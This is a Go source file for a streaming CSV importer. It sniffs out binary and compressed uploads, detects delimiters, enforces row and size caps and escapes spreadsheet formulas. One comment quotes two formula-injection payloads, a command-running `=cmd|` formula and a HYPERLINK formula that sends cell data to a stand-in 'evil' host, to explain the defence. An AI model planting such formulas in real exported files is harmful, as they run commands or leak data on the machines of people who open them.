package importer

import (
	"bufio"
	"bytes"
	"encoding/csv"
	"errors"
	"fmt"
	"io"
	"strings"
	"unicode/utf8"
)

// The read path, and the whole memory argument (IMP-T05):
//
//	blob.Store.Get(key)          streamed from object storage, never buffered
//	  bufio.Reader(64 KiB)       one fixed buffer for the whole job
//	    BOM strip + delimiter     first 4 KiB only, via Peek so nothing is consumed
//	      csv.Reader              ReuseRecord = true
//
// ReuseRecord is load-bearing, not an optimisation. Without it Go allocates a
// fresh []string and fresh backing strings per record, which for 50 000 rows is
// exactly the "streaming reader that is secretly a whole-file buffer" pattern.
// Callers MUST copy any value they intend to keep past the next Next() call;
// rowvalidate.go does, because it produces new strings from the validators.
//
// The design that fails IMP-T05, for contrast: ReadAll the object (25 MiB),
// csv.ReadAll it (90-140 MiB of retained strings), build 50 000 input structs
// (~75 MiB), accumulate every error row in memory. 250-350 MiB per job, over
// the ceiling at concurrency 2.

// ReadBufferSize is the one fixed buffer per job.
const ReadBufferSize = 64 << 10

// sniffWindow is how much of the head the content sniff and the delimiter
// detector look at.
const sniffWindow = 4 << 10

// ---------------------------------------------------------------------------
// Content sniffing
// ---------------------------------------------------------------------------

// ErrNotText is returned when the bytes are not plausibly a text CSV.
var ErrNotText = errors.New("importer: source is not a text CSV")

// binarySignatures are refused outright. No decompression is ever performed: a
// gzip or zip payload is not "unpacked with a limit", it is rejected, because
// the only reason to accept one is a convenience nobody asked for and the cost
// is a whole class of amplification attacks.
var binarySignatures = []struct {
	name  string
	magic []byte
}{
	{"gzip", []byte{0x1F, 0x8B}},
	{"zip", []byte{'P', 'K', 0x03, 0x04}},
	{"zip", []byte{'P', 'K', 0x05, 0x06}},
	{"pdf", []byte("%PDF")},
	{"elf", []byte{0x7F, 'E', 'L', 'F'}},
	{"pe", []byte{'M', 'Z'}},
	{"utf-16le", []byte{0xFF, 0xFE}},
	{"utf-16be", []byte{0xFE, 0xFF}},
	{"utf-32be", []byte{0x00, 0x00, 0xFE, 0xFF}},
	{"rar", []byte("Rar!")},
	{"7z", []byte{0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C}},
	{"ole2", []byte{0xD0, 0xCF, 0x11, 0xE0}}, // legacy .xls
}

// SniffCSV asserts what the bytes are NOT.
//
// CSV has no magic bytes, so this inverts media's check: rather than proving
// the content matches a declared type, it proves the content is not one of the
// formats a user mistakes for a CSV or an attacker sends as one, and that what
// remains decodes as UTF-8 text.
//
// detected is a short label for the error details when the check fails.
func SniffCSV(head []byte) (detected string, err error) {
	if len(head) == 0 {
		return "empty", ErrNotText
	}
	for _, sig := range binarySignatures {
		if bytes.HasPrefix(head, sig.magic) {
			return sig.name, ErrNotText
		}
	}
	body := StripBOM(head)
	// A NUL in the head means binary, or a UTF-16 payload whose BOM was
	// stripped by whatever produced it. Postgres cannot store NUL in text
	// either, so there is no reading under which this file is importable.
	if bytes.IndexByte(body, 0) >= 0 {
		return "binary", ErrNotText
	}
	// Validate UTF-8 over whole runes only: the window almost certainly cuts a
	// multi-byte rune in half, and that is not an encoding error.
	if trimmed := trimPartialRune(body); !utf8.Valid(trimmed) {
		return "non-utf8", ErrNotText
	}
	return "text/csv", nil
}

// trimPartialRune drops a trailing byte sequence that is the start of a rune
// the window cut in half.
func trimPartialRune(b []byte) []byte {
	for i := 0; i < 4 && len(b) > 0; i++ {
		if r, size := utf8.DecodeLastRune(b); r != utf8.RuneError || size > 1 {
			return b
		}
		b = b[:len(b)-1]
	}
	return b
}

// utf8BOM is stripped from the head of the file. The export writer emits one
// (Excel misreads UTF-8 without it), so stripping it here is what closes the
// round trip.
var utf8BOM = []byte{0xEF, 0xBB, 0xBF}

// StripBOM removes a leading UTF-8 byte-order mark.
func StripBOM(b []byte) []byte { return bytes.TrimPrefix(b, utf8BOM) }

// ---------------------------------------------------------------------------
// Delimiter detection
// ---------------------------------------------------------------------------

// candidateDelimiters are tried in preference order. Comma wins ties, because a
// comma file is overwhelmingly the common case and guessing semicolon on a tie
// produces a single-column import that looks like data loss.
var candidateDelimiters = []rune{',', ';', '\t', '|'}

// SniffDelimiter counts unquoted candidates in the first line.
func SniffDelimiter(head []byte) rune {
	line := head
	if i := bytes.IndexAny(line, "\r\n"); i >= 0 {
		line = line[:i]
	}
	best, bestCount := ',', 0
	for _, d := range candidateDelimiters {
		n := countUnquoted(string(line), d)
		if n > bestCount {
			best, bestCount = d, n
		}
	}
	return best
}

func countUnquoted(s string, d rune) int {
	inQuote := false
	n := 0
	for _, r := range s {
		switch {
		case r == '"':
			inQuote = !inQuote
		case r == d && !inQuote:
			n++
		}
	}
	return n
}

// ---------------------------------------------------------------------------
// Formula-injection escape, and its exact inverse
// ---------------------------------------------------------------------------

// dangerLead are the characters a spreadsheet treats as the start of a formula.
// `=cmd|'/c calc'!A1` executes and `=HYPERLINK("https://evil/?d="&A2)` exfiltrates,
// both on open, outside any browser sandbox — so no CSP, no nosniff and no
// output encoding helps. The file has to be safe as a file.
const dangerLead = "=+-@\t\r"

// ambiguousLead is dangerLead plus the escape marker itself. A field already
// beginning with an apostrophe followed by one of these must be escaped again,
// or the strip on import would eat a character the user typed.
func ambiguousLead(c byte) bool {
	return c == '\'' || strings.IndexByte(dangerLead, c) >= 0
}

// EscapeFormula is the WRITE half, used by the export writer AND the
// error-report writer.
func EscapeFormula(s string) string {
	if s == "" {
		return s
	}
	if strings.IndexByte(dangerLead, s[0]) >= 0 {
		return "'" + s
	}
	if s[0] == '\'' && len(s) > 1 && ambiguousLead(s[1]) {
		return "'" + s
	}
	return s
}

// StripFormulaGuard is the READ half, applied to every cell before validation.
//
// EscapeFormula and StripFormulaGuard are exact inverses:
// StripFormulaGuard(EscapeFormula(s)) == s for every s. That property is the
// whole reason both exist. Prefixing an apostrophe on export WITHOUT this strip
// — which is how most implementations do it — corrupts data on every round trip
// and is exactly what EXP-T02 catches.
func StripFormulaGuard(s string) string {
	if len(s) > 1 && s[0] == '\'' && ambiguousLead(s[1]) {
		return s[1:]
	}
	return s
}

// ---------------------------------------------------------------------------
// Scanner
// ---------------------------------------------------------------------------

// RecordError is a structural problem with one record.
type RecordError struct {
	RowNumber int
	Issue     string
	Message   string
}

func (e *RecordError) Error() string {
	return fmt.Sprintf("row %d: %s: %s", e.RowNumber, e.Issue, e.Message)
}

// Scanner reads RFC-4180 records off a stream with every cap enforced.
//
// RowNumber is the 1-BASED SOURCE ROW AS A SPREADSHEET SHOWS IT: the header is
// row 1, so the first data row is 2. It counts records, not physical lines, so
// a quoted embedded newline does not shift every subsequent row number — which
// is the difference between an error report a user can act on and one they
// cannot. This is stated three times in this codebase because an off-by-one
// here is the single most common support complaint in every CSV importer ever
// shipped.
type Scanner struct {
	rc io.ReadCloser
	br *bufio.Reader
	cr *csv.Reader

	header    []string
	delimiter rune

	row       int   // last record's spreadsheet row number; 1 after the header
	lastOff   int64 // csv input offset after the previous record
	sniffHead []byte
}

// NewScanner consumes the header and prepares the record reader.
//
// It returns ErrNotText for a payload that is not a plausible CSV, so the same
// function guards the API's synchronous path and the worker's.
func NewScanner(rc io.ReadCloser) (*Scanner, error) {
	br := bufio.NewReaderSize(rc, ReadBufferSize)

	// Peek rather than Read: nothing is consumed, so the csv.Reader below still
	// sees the whole stream and there is no second buffer to keep in sync.
	head, err := br.Peek(sniffWindow)
	if err != nil && !errors.Is(err, io.EOF) && !errors.Is(err, bufio.ErrBufferFull) {
		return nil, err
	}
	if detected, err := SniffCSV(head); err != nil {
		return nil, fmt.Errorf("%w (%s)", err, detected)
	}
	if bytes.HasPrefix(head, utf8BOM) {
		if _, err := br.Discard(len(utf8BOM)); err != nil {
			return nil, err
		}
		head = head[len(utf8BOM):]
	}

	s := &Scanner{rc: rc, br: br, delimiter: SniffDelimiter(head), sniffHead: head}

	cr := csv.NewReader(br)
	cr.Comma = s.delimiter
	cr.LazyQuotes = false
	cr.TrimLeadingSpace = true
	cr.ReuseRecord = true
	// -1 while reading the header; pinned to the header width immediately after,
	// so a short or long data row is a per-row error rather than a fatal one.
	cr.FieldsPerRecord = -1
	s.cr = cr

	rec, err := cr.Read()
	if err != nil {
		if errors.Is(err, io.EOF) {
			return nil, &RecordError{RowNumber: 1, Issue: IssueRequired,
				Message: "The file is empty."}
		}
		return nil, wrapCSVError(err, 1)
	}
	if len(rec) > MaxColumns {
		return nil, &RecordError{RowNumber: 1, Issue: IssueTooLong,
			Message: fmt.Sprintf("A CSV may have at most %d columns.", MaxColumns)}
	}

	// The header is the ONE record that must be copied out: ReuseRecord means
	// the next Read overwrites it.
	s.header = make([]string, len(rec))
	for i, h := range rec {
		s.header[i] = strings.TrimSpace(StripFormulaGuard(h))
	}
	s.row = 1
	s.lastOff = cr.InputOffset()
	return s, nil
}

// Header is the parsed header row, BOM- and guard-stripped and trimmed.
func (s *Scanner) Header() []string { return s.header }

// Delimiter is the detected field separator.
func (s *Scanner) Delimiter() rune { return s.delimiter }

// Row is the spreadsheet row number of the record most recently returned.
func (s *Scanner) Row() int { return s.row }

// Next returns the next data record.
//
// The returned slice is REUSED — copy anything you keep. Structural problems
// come back as *RecordError with the row already filled in and are recoverable:
// the caller records a row error and calls Next again.
func (s *Scanner) Next() ([]string, error) {
	rec, err := s.cr.Read()
	if err != nil {
		if errors.Is(err, io.EOF) {
			return nil, io.EOF
		}
		s.row++
		return nil, wrapCSVError(err, s.row)
	}
	s.row++

	off := s.cr.InputOffset()
	size := off - s.lastOff
	s.lastOff = off
	if size > MaxRecordBytes {
		return nil, &RecordError{RowNumber: s.row, Issue: IssueRecordTooLarge,
			Message: fmt.Sprintf("This row is larger than %d KB.", MaxRecordBytes>>10)}
	}
	for _, f := range rec {
		if len(f) > MaxFieldBytes {
			return nil, &RecordError{RowNumber: s.row, Issue: IssueFieldTooLarge,
				Message: fmt.Sprintf("A cell in this row is larger than %d KB.", MaxFieldBytes>>10)}
		}
	}
	if len(rec) != len(s.header) {
		return nil, &RecordError{RowNumber: s.row, Issue: IssueWrongFieldCount,
			Message: fmt.Sprintf("This row has %d columns; the header has %d.",
				len(rec), len(s.header))}
	}
	return rec, nil
}

// SkipTo fast-forwards past row n by parsing and discarding, so a retried job
// resumes where the last committed batch ended (IMP-T08).
//
// Parse-and-discard rather than a byte seek: a byte offset would be wrong the
// moment a quoted field contains a newline, and the resume pointer has to agree
// with the row numbers in the error report.
func (s *Scanner) SkipTo(n int) error {
	for s.row < n {
		if _, err := s.Next(); err != nil {
			if errors.Is(err, io.EOF) {
				return io.EOF
			}
			var rerr *RecordError
			if errors.As(err, &rerr) {
				// A row that was already recorded as an error on the first
				// attempt. Skipping it is exactly right.
				continue
			}
			return err
		}
	}
	return nil
}

// Close releases the underlying stream.
func (s *Scanner) Close() error {
	if s.rc == nil {
		return nil
	}
	return s.rc.Close()
}

func wrapCSVError(err error, row int) error {
	var pe *csv.ParseError
	if errors.As(err, &pe) {
		switch {
		case errors.Is(pe.Err, csv.ErrFieldCount):
			return &RecordError{RowNumber: row, Issue: IssueWrongFieldCount,
				Message: "This row does not have the same number of columns as the header."}
		case errors.Is(pe.Err, csv.ErrQuote), errors.Is(pe.Err, csv.ErrBareQuote):
			return &RecordError{RowNumber: row, Issue: IssueUnsupportedValue,
				Message: "This row has an unbalanced or misplaced quote."}
		}
	}
	return err
}

// ---------------------------------------------------------------------------
// Counting pass
// ---------------------------------------------------------------------------

// CountResult is what one full sequential pass over the object yields.
type CountResult struct {
	TotalRows int
	// SKUs is the lowercased set of every SKU in the file. Bounded by the
	// 50 000-row cap at roughly 2.4 MiB, and required for both the up-front
	// quota number and in-file duplicate detection.
	SKUs []string
	// Header and Delimiter come from the same pass, so the create path never
	// opens the object twice.
	Header    []string
	Delimiter rune
}

// ErrTooManyRowsScan aborts the counting pass at record MaxRows+1. Counting to
// the end of a 5-million-row file just to reject it is the DoS.
var ErrTooManyRowsScan = errors.New("importer: too many rows")

// Count streams the whole object once, counting RFC-4180 records and collecting
// the SKU set. O(1) memory beyond the SKU slice.
//
// skuIndex is the header position of the SKU column, or -1 to skip collection.
func Count(rc io.ReadCloser, skuColumn string) (CountResult, error) {
	sc, err := NewScanner(rc)
	if err != nil {
		return CountResult{}, err
	}
	defer sc.Close()

	out := CountResult{Header: sc.Header(), Delimiter: sc.Delimiter()}
	skuIndex := -1
	if skuColumn != "" {
		for i, h := range out.Header {
			if strings.EqualFold(h, skuColumn) {
				skuIndex = i
				break
			}
		}
	}
	if skuIndex >= 0 {
		out.SKUs = make([]string, 0, 1024)
	}

	for {
		rec, err := sc.Next()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			var rerr *RecordError
			if errors.As(err, &rerr) {
				// A structurally broken row still occupies a row: counting it
				// keeps total_rows equal to what the worker will process, and
				// the worker will report the same problem against the same row
				// number.
				out.TotalRows++
				if out.TotalRows > MaxRows {
					return out, ErrTooManyRowsScan
				}
				continue
			}
			return out, err
		}
		out.TotalRows++
		if out.TotalRows > MaxRows {
			return out, ErrTooManyRowsScan
		}
		if skuIndex >= 0 && skuIndex < len(rec) {
			sku := strings.ToLower(strings.TrimSpace(StripFormulaGuard(rec[skuIndex])))
			if sku != "" {
				// Copy: ReuseRecord means rec's backing array is about to be
				// overwritten. strings.ToLower already allocated unless the
				// value was already lowercase, so force a copy either way.
				out.SKUs = append(out.SKUs, strings.Clone(sku))
			}
		}
	}
	return out, nil
}
